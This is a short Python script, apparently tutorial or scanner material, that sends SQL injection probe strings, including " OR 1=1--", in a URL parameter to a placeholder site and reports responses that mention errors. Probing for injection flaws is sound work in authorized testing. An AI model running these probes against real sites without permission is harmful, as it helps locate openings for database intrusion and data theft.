import requests

url = "http://example.com/page.php?id="
payloads = ["'", '"', " OR 1=1--"]
for payload in payloads:
    r = requests.get(url + payload)
    if "error" in r.text.lower():
        print(f"Possible SQL Injection with payload: {payload}")
